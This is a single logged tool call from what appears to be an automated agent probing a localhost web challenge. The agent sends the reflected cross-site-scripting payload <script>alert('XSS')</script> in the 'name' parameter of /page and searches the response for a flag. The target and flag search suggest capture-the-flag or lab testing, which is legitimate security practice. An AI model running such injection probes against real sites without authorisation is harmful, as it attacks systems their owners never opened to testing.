# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"向 /page 的 name 参数注入 script payload，观察反射情况","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{},"method":"GET","query":{"name":"\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"regexp-match":"solution-text|XSS|flag|Sorry|script","url":"http://127.0.0.1:32848/page"},"identifier":"xss_reflect_test"}
```

